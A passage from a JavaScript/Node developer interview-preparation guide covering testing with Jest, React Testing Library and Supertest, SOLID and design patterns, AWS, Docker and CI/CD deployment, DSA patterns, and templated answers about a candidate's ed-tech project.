| Tests | one function/class/component | modules working together (route + service + DB) | real user flows through the UI |
| Speed | ms | seconds | slow |
| Tools | **Jest**, Vitest | **Supertest**, React Testing Library, Testcontainers | **Playwright**, Cypress |
| Example | `calculateDiscount()` | `POST /api/orders` saves to a test DB | user logs in, buys a course, sees receipt |

> 💡 "Testing trophy" (Kent C. Dodds): for frontends, focus most on **integration** tests: they give the most confidence per test.

### Jest basics 🃏

```js
// discount.js
function applyDiscount(price, percent) {
  if (percent < 0 || percent > 100) throw new Error('Invalid percent');
  return Math.round(price * (1 - percent / 100));
}

// discount.test.js
describe('applyDiscount', () => {
  test('applies a percentage discount', () => {
    expect(applyDiscount(1000, 10)).toBe(900);
  });

  test.each([[1000, 0, 1000], [1000, 100, 0], [999, 50, 500]])(
    'applyDiscount(%i, %i) = %i', (price, pct, expected) => {
      expect(applyDiscount(price, pct)).toBe(expected);
    });

  test('rejects invalid percent', () => {
    expect(() => applyDiscount(100, 150)).toThrow('Invalid percent');
  });
});
```

| Matcher | Use |
|---|---|
| `toBe` | primitives / same reference |
| `toEqual` | deep equality of objects/arrays |
| `toMatchObject` | partial object match |
| `toThrow` | errors |
| `toHaveBeenCalledWith` | mocks |
| `resolves` / `rejects` | promises: `await expect(p).rejects.toThrow()` |

Hooks: `beforeAll`, `beforeEach`, `afterEach`, `afterAll`. Pattern: **Arrange → Act → Assert**.

### Mocking & stubbing 🎭

| Term | Meaning |
|---|---|
| **Stub** | replaces a function with a fixed answer |
| **Mock** | a fake that also **records calls** so you can assert on them |
| **Spy** | wraps the real function and records calls |
| Fake | a working lightweight version (in-memory DB) |

```js
// Mock a whole module
jest.mock('./emailService');
const emailService = require('./emailService');
emailService.send.mockResolvedValue({ ok: true });

await registerUser({ email: 'a@x.com' });
expect(emailService.send).toHaveBeenCalledWith('a@x.com', expect.stringContaining('Welcome'));

// Spy
const spy = jest.spyOn(console, 'error').mockImplementation(() => {});

// Timers
jest.useFakeTimers();
debounced(); jest.advanceTimersByTime(300); expect(fn).toHaveBeenCalledTimes(1);

// Reset between tests
afterEach(() => jest.clearAllMocks());
```

> ⚠️ **Don't over-mock.** If everything is mocked, you're testing your mocks. Mock the **boundaries** (network, email, payment gateway, time), not your own logic.

### React Testing Library 🧪

**Philosophy:** test what the **user sees and does**, not implementation details (state, internal functions).

```jsx
import { render, screen } from '@testing-library/react';
import userEvent from '@testing-library/user-event';

test('shows an error for an invalid email', async () => {
  const user = userEvent.setup();
  render(<LoginForm onSubmit={jest.fn()} />);

  await user.type(screen.getByLabelText(/email/i), 'wrong');
  await user.click(screen.getByRole('button', { name: /log in/i }));

  expect(await screen.findByText(/invalid email/i)).toBeInTheDocument();
});
```

| Query | When |
|---|---|
| `getBy...` | must exist now (throws if not) |
| `queryBy...` | may **not** exist → `expect(queryByText('x')).toBeNull()` |
| `findBy...` | **async**: waits for it to appear |

Priority: `getByRole` > `getByLabelText` > `getByText` > `getByTestId` (last resort). Mock APIs with **MSW** (Mock Service Worker).

### Supertest: API integration tests 🚂

```js
const request = require('supertest');
const app = require('../app');   // export app WITHOUT calling listen()

describe('POST /api/users', () => {
  beforeAll(() => connectTestDb());       // separate test DB (or mongodb-memory-server / Testcontainers)
  afterEach(() => User.deleteMany({}));
  afterAll(() => disconnectTestDb());

  it('creates a user', async () => {
    const res = await request(app).post('/api/users').send({ name: 'A', email: 'a@x.com', password: 'secret123' });
    expect(res.status).toBe(201);
    expect(res.body.data).toMatchObject({ email: 'a@x.com' });
    expect(res.body.data.password).toBeUndefined();
  });

  it('rejects a duplicate email', async () => {
    await User.create({ name: 'A', email: 'a@x.com', password: 'x' });
    const res = await request(app).post('/api/users').send({ name: 'B', email: 'a@x.com', password: 'secret123' });
    expect(res.status).toBe(409);
  });

  it('requires auth', async () => {
    await request(app).get('/api/me').expect(401);
  });
});
```

### Test coverage 📏

`jest --coverage` reports **statements, branches, functions, lines** executed by tests.

- Useful to **find untested code**, especially branches (error paths).
- **100% coverage ≠ bug-free**: it shows code ran, not that it was checked correctly.
- Sensible target: ~70–80%, higher for critical logic (payments, auth). Enforce with `coverageThreshold` in CI.

**TDD (Test-Driven Development):** 🔴 write a failing test → 🟢 write minimum code to pass → 🔵 refactor.

### ESLint, Prettier & code reviews 🧹

| Tool | Job |
|---|---|
| **ESLint** | finds **problems**: unused vars, missing `await`, hooks rules, bad patterns |
| **Prettier** | **formatting** only (quotes, spacing, line length) |
| Husky + lint-staged | run them on **git commit** |
| TypeScript | type errors |
| CI pipeline | lint + type-check + tests on every PR |

**What I look for in a code review:**

| Area | Questions |
|---|---|
| Correctness | does it do what the ticket says? edge cases, error handling, null checks |
| Security | input validation, auth checks, secrets, injection |
| Performance | N+1 queries, missing indexes, unnecessary re-renders, large payloads |
| Readability | clear names, small functions, no duplication |
| Tests | are the important paths tested? |
| Design | right layer (controller vs service), backward-compatible API changes |

Tone: comment on the **code, not the person**; explain **why**; separate "must fix" from "nit"; approve when good enough.

### SOLID principles 🧱

| Principle | Meaning | Example |
|---|---|---|
| **S**ingle Responsibility | one reason to change | controller (HTTP) ≠ service (logic) ≠ repository (DB) |
| **O**pen/Closed | open to extension, closed to modification | add a new payment provider by adding a class, not editing a giant `if/else` |
| **L**iskov Substitution | subclasses can replace the parent without breaking things | a `ReadOnlyRepo` that throws on `save()` breaks code expecting a `Repo` |
| **I**nterface Segregation | small focused interfaces | don't force a class to implement methods it doesn't use |
| **D**ependency Inversion | depend on **abstractions**, not concrete classes | service depends on a `PaymentGateway` interface, not directly on Razorpay |

```js
// Open/Closed + Dependency Inversion: strategy map instead of if/else
const gateways = { razorpay: new RazorpayGateway(), stripe: new StripeGateway() };
function pay(order) {
  return gateways[order.provider].charge(order);   // add PayPal → add one entry, no edits here
}
```

### Dependency injection 💉

Pass dependencies **in** instead of creating them **inside**. Makes code testable and swappable.

```js
// ❌ hard-wired: can't test without a real DB and email server
class UserService {
  async register(data) {
    const user = await new MongoUserRepo().create(data);
    await new SendGridMailer().send(user.email);
  }
}

// ✅ injected
class UserService {
  constructor({ userRepo, mailer }) { this.userRepo = userRepo; this.mailer = mailer; }
  async register(data) {
    const user = await this.userRepo.create(data);
    await this.mailer.send(user.email);
    return user;
  }
}

// production
const service = new UserService({ userRepo: new MongoUserRepo(), mailer: new SendGridMailer() });
// test
const service = new UserService({ userRepo: { create: jest.fn(async d => d) }, mailer: { send: jest.fn() } });
```

Frameworks with DI containers: **NestJS**, Angular, InversifyJS, awilix.

### Design patterns (JS/Node) 🧩

| Pattern | Idea | Where you've seen it |
|---|---|---|
| **Singleton** | one shared instance | DB connection, logger (Node's `require` cache makes modules singletons) |
| **Factory** | a function decides which object to create | `createPaymentGateway(type)` |
| **Observer / Pub-Sub** | subscribers notified of events | `EventEmitter`, DOM events, Redux store |
| **Middleware / Chain of Responsibility** | each handler passes to the next | Express middleware |
| **Strategy** | swap algorithms behind one interface | payment providers, sort strategies |
| **Decorator** | wrap to add behaviour | HOCs, `memoize(fn)`, NestJS decorators |
| **Adapter** | convert one interface to another | wrapping a third-party SDK |
| **Repository** | hide data access behind an interface | `userRepo.findByEmail()` |
| **Module** | encapsulate private state | closures, ES modules |
| **Proxy** | control access to an object | JS `Proxy`, caching proxies |

### Clean code 🧼

| Rule | Example |
|---|---|
| Meaningful names | `daysUntilExpiry`, not `d` |
| Small functions that do one thing | split `processOrder` into `validate`, `charge`, `notify` |
| **Early returns** instead of deep nesting | `if (!user) return;` |
| No magic numbers | `const MAX_LOGIN_ATTEMPTS = 5` |
| DRY, but don't over-abstract | duplicate twice, abstract on the third time |
| **KISS / YAGNI** | simplest solution; don't build for imaginary needs |
| Handle errors explicitly | no empty `catch {}` |
| Comments explain **why**, not what | the code shows what |
| Consistent structure | same folder layout and naming across modules |

### ✅ Key takeaways

- Many fast unit tests, fewer integration tests, a few E2E tests.
- Mock only boundaries (network, time, email, payment).
- RTL: test behaviour through roles/labels, like a user.
- Supertest: export `app` without `listen`, use a separate test DB.
- Coverage finds gaps; it doesn't prove correctness.
- SOLID + DI → code that's easy to test and extend.

[⬆ Back to contents](#-contents)

---

## 27. AWS, Docker & Deployment

> **In one line:** know how your code gets from **Git to production**: build a container, ship it through CI/CD, run it on AWS behind a load balancer, and watch it with logs and metrics.

🧪 **Practice:** `26-devops-aws/`  ·  📌 **Why here:** How the whole system gets built, shipped and monitored.

### The big picture 🗺️

```
Developer ─push─▶ GitHub ─▶ CI/CD (GitHub Actions)
                              │ lint → test → build Docker image → push to ECR
                              ▼
                     Deploy to ECS / EC2 (rolling / blue-green)
                              │
Users ─▶ Route 53 (DNS) ─▶ CloudFront (CDN) ─▶ ALB (load balancer) ─▶ Node containers (multi-AZ)
                                     │                                   │
                                  S3 (React build, uploads)          RDS / MongoDB Atlas, ElastiCache (Redis), SQS
                                                                         │
                                                                     CloudWatch (logs, metrics, alarms)
```

### Core AWS services ☁️

| Service | What it is | Interview one-liner |
|---|---|---|
| **EC2** | virtual servers | you manage the OS; choose instance type; use **Auto Scaling Groups** across AZs |
| **S3** | object storage | files/static sites; 11 nines durability; private by default; **pre-signed URLs** for uploads/downloads |
| **IAM** | identity & permissions | users, groups, **roles**, **policies**; **least privilege** |
| **VPC** | your private network | subnets, route tables, security groups |
| **ELB / ALB** | load balancer | ALB = Layer 7 (path/host routing, HTTPS, health checks) |
| **CloudWatch** | monitoring | logs, metrics, alarms, dashboards |
| **ECR** | container registry | stores Docker images |
| **ECS** (+ Fargate) | container orchestration | runs containers; Fargate = no servers to manage |
| **Lambda** | serverless functions | pay per run; good for events/cron; cold starts, 15-min limit |
| **RDS / Aurora** | managed SQL DB | backups, Multi-AZ failover, read replicas |
| **ElastiCache** | managed Redis | caching, sessions |
| **SQS / SNS** | queue / pub-sub | decoupling, background jobs |
| **CloudFront** | CDN | caches content at edge locations |
| **Route 53** | DNS | domains, routing policies, health checks |
| **Secrets Manager / SSM Parameter Store** | secrets & config | no secrets in code |
| **ACM** | TLS certificates | free certs for ALB/CloudFront |

**Region** = geographic area (Mumbai `ap-south-1`). **Availability Zone (AZ)** = separate data centre in a region. Run in **2+ AZs** for high availability.

### IAM: roles & policies 🔐

```json
{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Action": ["s3:GetObject", "s3:PutObject"],
    "Resource": "arn:aws:s3:::my-app-uploads/*"
  }]
}
```

| Concept | |
|---|---|
| **User** | a person/app with long-term credentials (avoid access keys where possible) |
| **Group** | users sharing permissions |
| **Role** | temporary credentials **assumed** by a service (EC2, ECS task, Lambda) ⭐ |
| **Policy** | JSON permissions: Effect, Action, Resource, Condition |
| Evaluation | default **deny** → explicit allow → an explicit **deny always wins** |

> ✅ Give your EC2/ECS app an **IAM role**. Never put AWS access keys in code or `.env` on servers. Enable MFA on root; don't use root daily.

### VPC basics 🌐

```
VPC 10.0.0.0/16
├── Public subnet  (AZ-a, AZ-b) → ALB, NAT Gateway        route: 0.0.0.0/0 → Internet Gateway
└── Private subnet (AZ-a, AZ-b) → app servers, databases   route: 0.0.0.0/0 → NAT (outbound only)
```

| | Security group | Network ACL |
|---|---|---|
| Level | instance (ENI) | subnet |
| State | **stateful** (return traffic allowed automatically) | stateless |
| Rules | allow only | allow + deny |

Rule of thumb: only the **load balancer** is public. App servers accept traffic **only from the ALB's security group**; the DB accepts only from the **app's** security group.

### Docker: images & containers 🐳

| Image | Container |
|---|---|
| a read-only **template** (app + dependencies + OS layers) | a **running instance** of an image |
| like a class | like an object |
| built from a Dockerfile | `docker run` |

| Container | Virtual machine |
|---|---|
| shares the host **kernel**, starts in seconds, MBs | full guest OS, minutes, GBs |

**Why Docker:** "works on my machine" → same environment everywhere; easy scaling; isolation.

#### A production Dockerfile for Node (multi-stage)

```dockerfile
# ---- build stage ----
FROM node:22-alpine AS build
WORKDIR /app
COPY package*.json ./
RUN npm ci                       # install exact versions from the lockfile
COPY . .
RUN npm run build                # e.g. compile TypeScript

# ---- runtime stage ----
FROM node:22-alpine
WORKDIR /app
ENV NODE_ENV=production
COPY package*.json ./
RUN npm ci --omit=dev            # no dev dependencies in production
COPY --from=build /app/dist ./dist
USER node                        # don't run as root
EXPOSE 3000
HEALTHCHECK CMD wget -qO- http://localhost:3000/health || exit 1
CMD ["node", "dist/server.js"]
```

| Best practice | Why |
|---|---|
| Copy `package*.json` **before** the source | layer caching: dependencies only reinstall when they change |
| Multi-stage builds | small images, no build tools in production |
| `.dockerignore` (`node_modules`, `.env`, `.git`) | smaller, no secrets in the image |
| Small base (`alpine`/`slim`), pinned versions | size, security, reproducibility |
| Non-root `USER` | security |
| One process per container; config via env vars | 12-factor apps |

```bash
docker build -t myapp:1.0 .
docker run -d -p 3000:3000 --env-file .env --name api myapp:1.0
docker ps        docker logs -f api        docker exec -it api sh        docker stop api
```

### Docker Compose 🎼

Run a **multi-container** app locally with one command.

```yaml
# docker-compose.yml
services:
  api:
    build: .
    ports: ["3000:3000"]
    env_file: .env
    environment:
      MONGO_URI: mongodb://mongo:27017/app      # service name = hostname
      REDIS_URL: redis://redis:6379
    depends_on: [mongo, redis]
  mongo:
    image: mongo:7
    volumes: [mongo-data:/data/db]               # data survives restarts
  redis:
    image: redis:7-alpine
volumes:
  mongo-data:
```

```bash
docker compose up -d --build      docker compose logs -f api      docker compose down
```

### Nginx 🟩

Used as a **reverse proxy** in front of Node.

```nginx
upstream node_app {
  server 127.0.0.1:3000;
  server 127.0.0.1:3001;          # load-balance across instances
}

server {
  listen 443 ssl http2;
  server_name myapp.com;
  ssl_certificate     /etc/letsencrypt/live/myapp.com/fullchain.pem;
  ssl_certificate_key /etc/letsencrypt/live/myapp.com/privkey.pem;

  gzip on;
  client_max_body_size 10M;

  location / {                     # React build (SPA)
    root /var/www/app;
    try_files $uri /index.html;    # client-side routing
  }

  location /api/ {
    proxy_pass http://node_app;
    proxy_set_header Host $host;
    proxy_set_header X-Real-IP $remote_addr;
    proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
  }

  location /socket.io/ {           # WebSockets
    proxy_pass http://node_app;
    proxy_http_version 1.1;
    proxy_set_header Upgrade $http_upgrade;
    proxy_set_header Connection "upgrade";
  }
}
```

Jobs: **TLS termination**, load balancing, serving static files fast, gzip, caching, rate limiting, hiding the app servers. Behind a proxy, set `app.set('trust proxy', 1)` in Express so `req.ip` and secure cookies work.

### CI/CD pipelines 🔁

| CI (Continuous Integration) | CD (Continuous Delivery / Deployment) |
|---|---|
| every push: install → lint → test → build | automatically release to staging/production |

```yaml
# .github/workflows/deploy.yml
name: CI/CD
on:
  push: { branches: [main] }
  pull_request:

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with: { node-version: 22, cache: npm }
      - run: npm ci
      - run: npm run lint
      - run: npm test -- --coverage

  deploy:
    needs: test
    if: github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: aws-actions/configure-aws-credentials@v4     # OIDC role, no stored keys
        with: { role-to-assume: ${{ secrets.AWS_ROLE_ARN }}, aws-region: ap-south-1 }
      - run: |
          aws ecr get-login-password | docker login --username AWS --password-stdin $ECR
          docker build -t $ECR/api:${{ github.sha }} .
          docker push $ECR/api:${{ github.sha }}
      - run: aws ecs update-service --cluster prod --service api --force-new-deployment
```

> 💡 Tag images with the **git commit SHA** (not just `latest`) → you always know what's running and can roll back to an exact version.

### Git branching & merging 🌿

| Strategy | How |
|---|---|
| **Feature branch / GitHub Flow** ⭐ | `main` always deployable; `feature/xyz` → PR → review → merge → deploy |
| Git Flow | `main`, `develop`, `feature/*`, `release/*`, `hotfix/*` (more ceremony) |
| Trunk-based | tiny, frequent merges to main + **feature flags** |

| Merge | Rebase | Squash |
|---|---|---|
| keeps history, adds a merge commit | rewrites your commits on top of main → linear history | all branch commits → one commit |
| safe for shared branches | **never rebase shared/public branches** | clean main history |

```bash
git checkout -b feature/payment-retry
git add . && git commit -m "feat: retry failed payment webhooks"
git fetch origin && git rebase origin/main     # update your branch
git push -u origin feature/payment-retry       # open a PR
git revert <sha>      # undo a commit safely on a shared branch (new commit)
git cherry-pick <sha> # copy one commit to another branch (hotfix)
git stash             # park uncommitted work
```

**Merge conflict:** Git can't auto-merge the same lines → open the file, choose/combine changes between `<<<<<<<` and `>>>>>>>`, test, `git add`, continue.

### Environment config, logging & monitoring 📋

**Environments:** dev → staging (production-like) → production. Same code, **different config** via environment variables (12-factor). Validate env at startup; secrets from **Secrets Manager / SSM**.

**Logging:** structured JSON logs (`pino`), log levels (error/warn/info/debug), **request/correlation id**, never log passwords/tokens/card numbers, ship to **CloudWatch / ELK / Datadog**.

**Monitoring & alerts:** CPU, memory, latency p95/p99, error rate (5xx), DB connections, queue length → **CloudWatch alarms** → Slack/PagerDuty. **Health check** endpoint (`/health`) for the load balancer.

### Production deployment & rollback 🚀

| Strategy | How | Rollback |
|---|---|---|
| **Rolling** | replace instances a few at a time | redeploy the previous version |
| **Blue-green** | run new (green) next to old (blue); switch traffic at once | switch back instantly ⭐ |
| **Canary** | send 5% of traffic to the new version, watch metrics, increase | route 100% back to old |
| Feature flags | deploy code switched off; turn on for some users | turn the flag off (no deploy) |

**Rollback checklist:**
- Keep previous **image tags** → redeploy the last good SHA.
- **Database migrations must be backward compatible** (expand → migrate → contract): add a new column first, deploy code that uses it, remove the old column **later**. Otherwise you can't roll back the code.
- Automate rollback on failed health checks (ECS deployment circuit breaker).

### ✅ Key takeaways

- App in private subnets behind an ALB in 2+ AZs; DB not public.
- Apps use **IAM roles**, least privilege; secrets in Secrets Manager.
- Docker: multi-stage, `npm ci`, non-root, `.dockerignore`, layer caching.
- CI on every PR; CD from main; images tagged with the commit SHA.
- Blue-green/canary for safe releases; backward-compatible DB migrations make rollback possible.

[⬆ Back to contents](#-contents)

---

# Part 11: Interview Day

## 28. Coding Challenges

> **In one line:** live-coding rounds mix the concepts from earlier chapters. Here's how to approach them.

🧪 **Practice:** `15-coding-challenges/`  ·  📌 **Why here:** Mixes every JS concept, so practise it near the end.

### How to solve one in an interview 🧠

1. **Repeat the problem** in your own words.
2. **Ask about edge cases:** empty input? wrong types? Should it mutate the input?
3. **Write 2–3 examples** (input → output) before coding.
4. **Say your plan out loud**, then code.
5. **Test** with your examples, then the edge cases.
6. **Mention improvements:** time/space complexity, what you'd add with more time.

> 💡 Interviewers care about **how you think** as much as the final code. Keep talking.

### What's in this folder

| Challenge | Concepts it tests |
|---|---|
| `sum(1)(2)(3)()` | closures, currying, rest params |
| `chunk(arr, size)` | loops, `slice` |
| `groupBy(arr, key)` | `reduce`, functions as arguments |
| `promisify(fn)` | promises, error-first callbacks, `this` + `call` |
| `withTimeout(promise, ms)` | `Promise.race`, timers, cleanup |
| `MyPromise` | everything about promises: states, chaining, microtasks |

### Patterns that keep coming up 🔁

| If the question says... | Reach for... |
|---|---|
| "remember something between calls" | a **closure** |
| "call it later / with a different `this`" | `apply` / `call` / `bind` |
| "turn an array into one value / object" | `reduce` |
| "wait for several things" | `Promise.all` / `allSettled` |
| "limit how often" | debounce / throttle |
| "nested data of unknown depth" | **recursion** (or a stack) |
| "fast lookups / count things" | `Map` / `Set` / an object |
| "the most recent N items" | `Map` order (LRU) |

### Also practise these (already in other folders)

| Challenge | Folder |
|---|---|
| debounce, throttle, curry, compose | `05-functional` |
| `call` / `apply` / `bind` polyfills | `02-this-call-apply-bind` |
| `map` / `filter` / `reduce` / `flat` polyfills | `04-array-methods` |
| `Promise.all` / `race` / `any`, concurrency limit, retry | `06-promises-event-loop` |
| deep clone, deep equal, `get` | `07-objects` |
| EventEmitter, LRU cache | `08-patterns` |
| `useDebounce`, `useFetch`, todo app | `13-react/questions.md` (Part B) |

[⬆ Back to contents](#-contents)

---

## 29. DSA Coding in JavaScript

> **In one line:** most interview coding questions are solved with a handful of **patterns**. Recognise the pattern, state the **Big-O**, then code it cleanly.

🧪 **Practice:** `27-dsa-coding/`  ·  📌 **Why here:** Classic algorithm warm-ups: patterns, Big-O, and how to talk while coding.

### Big-O in 60 seconds ⏱️

| Big-O | Name | Example | n = 1,000,000 |
|---|---|---|---|
| O(1) | constant | `map.get(k)`, `arr[i]`, `push`/`pop` | instant |
| O(log n) | logarithmic | binary search | ~20 steps |
| O(n) | linear | one loop | 1M steps |
| O(n log n) | | merge sort, `.sort()` | ~20M |
| O(n²) | quadratic | nested loops | 10¹² ❌ too slow |

**JS costs to know:** `arr.shift()`/`unshift()` = **O(n)** (re-indexes everything). `arr.includes()`/`indexOf()` = O(n). `Map`/`Set`/object lookup = **O(1)** average. `.sort()` = O(n log n). String `+=` in a loop is fine in modern engines.

### The patterns 🧩

| Pattern | Spot it when… | Problems here |
|---|---|---|
| **Frequency map** (object/Map) | counting, duplicates, "appears once", anagrams | `charFrequency`, `firstNonRepeatingChar`, `isAnagram`, `removeDuplicates` |
| **Hash lookup** "have I seen the complement?" | pair sums, "exists before?" | `twoSum` |
| **Two pointers** | sorted arrays, palindromes, reversing | `isPalindrome` |
| **Sliding window** | "longest/shortest substring/subarray with…" | `longestUniqueSubstring` |
| **Running best** (one pass) | max/min/second max, Kadane | `secondLargest`, `maxSubarraySum` |
| **Stack** | matching brackets, undo, "previous greater" | `isValidParentheses` |
| **Binary search** | **sorted** input, "find in O(log n)" | `binarySearch` |
| **Divide & conquer** | split in half, solve, combine | `mergeSort` |

### Walkthroughs 🚶

#### Second largest (one pass, O(n))

```
[10, 5, 8, 20]
n=10 → first=10, second=-∞
n=5  → second=5
n=8  → second=8
n=20 → second=10 (old first), first=20   → answer 10
```

Watch out for **duplicates of the max** (`[20, 20, 10]` → 10, not 20) and arrays with no answer → `null`.

#### Two Sum (O(n) with a Map)

```js
// for each number, ask: "have I already seen target - n?"
[2, 7, 11, 15], target 9
i=0: need 7, not seen → store {2: 0}
i=1: need 2, seen at 0 → [0, 1] ✅
```

Brute force with two loops is O(n²). Mention it first, then improve. Interviewers love that progression.

#### Sliding window: longest substring without repeats

```
"abcabcbb"
 [abc]       → 3
  a[bca]     → 'a' repeated: move start past the old 'a'
   ...
```

Keep `lastSeen` positions; when a char repeats **inside** the window, jump `start` to `lastSeen + 1`.

#### Kadane: max subarray sum

At each number: **extend** the current run or **start fresh** here, whichever is bigger. Track the best seen.

#### Valid parentheses (stack)

Push openers. On a closer, pop and check it matches. At the end the stack must be **empty**.

#### Binary search

```js
while (lo <= hi) {
  const mid = Math.floor((lo + hi) / 2);
  if (arr[mid] === target) return mid;
  arr[mid] < target ? (lo = mid + 1) : (hi = mid - 1);
}
```

Common bugs: `lo < hi` instead of `<=`, forgetting `+ 1` / `- 1` (infinite loop).

### Sorting cheat sheet 📊

| Algorithm | Best | Average | Worst | Space | Stable | Note |
|---|---|---|---|---|---|---|
| Bubble | O(n) | O(n²) | O(n²) | O(1) | ✅ | teaching only |
| Insertion | O(n) | O(n²) | O(n²) | O(1) | ✅ | great for nearly-sorted / small |
| **Merge** | O(n log n) | O(n log n) | O(n log n) | O(n) | ✅ | predictable |
| **Quick** | O(n log n) | O(n log n) | O(n²) | O(log n) | ❌ | fastest in practice |
| JS `.sort()` | | O(n log n) | | | ✅ (TimSort in V8) | **sorts as strings by default!** |

```js
[10, 9, 1].sort();               // [1, 10, 9] ❌
[10, 9, 1].sort((a, b) => a - b); // [1, 9, 10] ✅
```

### Stack vs queue 📚

| | Stack (LIFO) | Queue (FIFO) |
|---|---|---|
| Order | last in, first out | first in, first out |
| JS | `push` / `pop`: both O(1) ✅ | `push` / `shift` → shift is **O(n)** ❌ → use a head index or linked list |
| Uses | call stack, undo, brackets, DFS | task queues, BFS, rate limiting, print jobs |

### Other classics to know (already in this workspace)

| Problem | Where |
|---|---|
| Flatten a nested array | `04-array-methods` |
| Custom `map` / `filter` / `reduce` | `04-array-methods` |
| Debounce / throttle | `05-functional` |
| Custom `Promise.all` / `race` / `allSettled` / `any` | `06-promises-event-loop` |
| **Limit concurrent API calls** (`runWithLimit`) | `06-promises-event-loop` |
| Deep clone | `07-objects` |
| **LRU cache** | `08-patterns` |
| Group by property, chunk, currying `sum(1)(2)()` | `15-coding-challenges` |

### How to talk while coding 🗣️

1. **Repeat the problem** and ask about edge cases (empty input? duplicates? negatives? case-sensitive?).
2. Say the **brute force** and its Big-O.
3. Say the **better idea** ("a Map gives O(1) lookups, so this becomes O(n)").
4. Code it, naming things clearly.
5. **Dry-run** one example out loud.
6. State the final **time and space** complexity.

### ✅ Key takeaways

- Counting / duplicates → **frequency map**. Pairs → **hash lookup**. Substrings → **sliding window**.
- Sorted input → **binary search** or **two pointers**.
- Avoid `shift()` in hot loops; `.sort()` needs a comparator for numbers.
- Always state Big-O for time **and** space.

[⬆ Back to contents](#-contents)

---

## 30. Your Projects & Behavioural Questions

> **In one line:** at 4–5 years, interviewers spend real time on **what you built and why**. A clear story of **problem → approach → decision → result** beats any memorised definition.

🧪 **Practice:** `28-projects-behavioral/`  ·  📌 **Why here:** Last, because your project answers draw on every chapter above.

### The answer formulas 🧱

#### STAR (for "tell me about a time…")

| | What to say | Share of answer |
|---|---|---|
| **S**ituation | context in 1–2 lines | 10% |
| **T**ask | what *you* had to achieve | 10% |
| **A**ction | what **you** did, technical detail, the **why** behind choices | 60% |
| **R**esult | measurable outcome + what you learned | 20% |

#### For technical decisions: PADR

**Problem** → **Alternatives** you considered → **Decision** + why → **Result / trade-off**.

> 💡 Say **"I"** for your contribution and **"we"** for the team. Interviewers are judging *your* part.

### Explain your application architecture 🏗️

Practise drawing this in 60 seconds on paper or a whiteboard.

```
[React SPA] ──HTTPS──▶ [Nginx / Load balancer] ──▶ [Node.js + Express API]
   │                                                   ├── routes → controllers → services → data layer
   │                                                   ├── Auth (JWT + refresh tokens / sessions)
   │                                                   ├── Payment gateway integration + webhooks
   │                                                   ├── File/question-bank import (Word → structured data)
   │                                                   └── Background jobs [if any]
   ▼                                                   ▼
 [CDN/static]                               [SQL Server]   [Redis cache? S3/file storage?]
```

**60-second script:**

> "Insight IAS is an [ed-tech platform for UPSC/IAS aspirants: courses, test series, question banks, payments]. The frontend is a React SPA, and the backend is a Node.js/Express REST API with **SQL Server** as the main database. The backend follows a **routes → controllers → services → data-access** structure. Users authenticate with [JWT access + refresh tokens]. Payments go through [Razorpay/PayU/...] with **webhook verification**. Admins upload question banks as **Word files**, which we parse into structured questions. It's deployed on [AWS EC2 / IIS / Azure...] behind [Nginx]. It serves about [N users / N concurrent students during tests]."

### Why Node.js and React? ⚛️🟢

> "The workload is **I/O-heavy**: API calls, DB queries, file uploads. That suits Node's non-blocking model. Using **JavaScript on both sides** let a small team share validation logic and move fast, and npm had mature libraries for everything we needed (Word parsing, payment SDKs, JWT). React's component model fit the UI well: test screens, dashboards and question editors are built from reusable pieces, and the ecosystem (React Router, forms, state management) is strong. **Trade-off:** Node isn't ideal for CPU-heavy work, so heavy processing like [large document parsing] [is kept async / chunked / moved to a worker]."

### Backend structure: routes, controllers, services 📁

> "Routes only map URLs and middleware. Controllers read the request and send the response. **Services hold the business logic** and don't know about `req`/`res`, so they're reusable and testable. A data-access layer runs **parameterised SQL / stored procedures**. Cross-cutting concerns are middleware: auth, role checks, validation, a **central error handler**, request logging."

See [18-express-api](18-express-api/learn.md) section 4 for the folder layout to describe.

### Payment gateway integration 💳

> "**[Gateway name]**. Flow: the server creates an order with the **amount from our DB, never from the client**, and stores it as PENDING. The client completes payment in the gateway's checkout. We confirm in two ways: the client's callback, which we **verify by signature** on the server, and the gateway's **webhook**, also signature-verified. Updating the order to PAID is **idempotent**: a unique payment reference plus a status check, so duplicate webhooks or retries don't double-enrol. [We had a reconciliation job / manual report for mismatches.] The hardest part was [e.g. users closing the tab after paying → solved by relying on the webhook, not the redirect]."

Details: [23-system-design](23-system-design/learn.md) section 18, [18-express-api](18-express-api/learn.md) sections 12 and 14.

### Importing Word question banks 📄

> "Admins upload `.docx` files with hundreds of questions in a fixed format. I used [**mammoth** / **docx** / **officegen** / a custom XML parser] to read the document, then parsed it into structured records: question, options, correct answer, explanation, subject/topic, images/equations. Steps: **upload (Multer, size/type limits) → parse → validate each question → report errors with line/question numbers → bulk insert in a transaction**. Challenges: [inconsistent formatting, images and math symbols, Hindi/Unicode text, very large files]. Solutions: [strict template + validation report, storing images in file storage with references, streaming/chunked processing, bulk inserts instead of row-by-row]. Result: [X hours of manual entry → minutes; N questions imported]."

### Optimising SQL Server queries 🔍

> "A [report / dashboard / test-result] page took [X seconds]. I checked the **actual execution plan** and `STATISTICS IO`, and found [a table scan on a large table / key lookups / a non-SARGable `WHERE` with a function on a date column / an N+1 pattern from the API]. I [added a **covering non-clustered index** / rewrote the predicate to be SARGable / replaced a cursor with a set-based query / moved logic into a stored procedure / added pagination with OFFSET-FETCH / batched queries]. It went from [X s to Y ms]. I also [updated statistics / cached the result]."

Details: [22-sql](22-sql/learn.md) sections 7 and 13.

### Authentication & authorisation 🔐

> "Passwords are hashed with **bcrypt**. Login issues a short-lived **JWT access token** and a **refresh token** [in an HttpOnly, Secure, SameSite cookie / stored server-side]. An auth middleware verifies the token on every request and puts the user on `req.user`. **Authorisation is role-based** (student, teacher, admin), checked in middleware, plus **ownership checks**: a student can only see their own results. On the React side, a context holds the user and protected routes redirect to login, but the **server always enforces** access. [Extra: single active session per student for test integrity / OTP login / rate-limited login.]"

### Handling large file uploads 📤

> "We limit size and type with **Multer**, stream to disk/storage instead of buffering in memory, and generate unique file names. For very large files the better design is **pre-signed URLs** so the client uploads directly to S3 in **multipart chunks** and the server only stores the metadata. Processing (parsing, thumbnails) runs **asynchronously** so the request returns immediately. [What you actually did.]"

### The most difficult production issue 🔥

Prepare **one** real story using STAR. Good candidates:

| Type | Example shape |
|---|---|
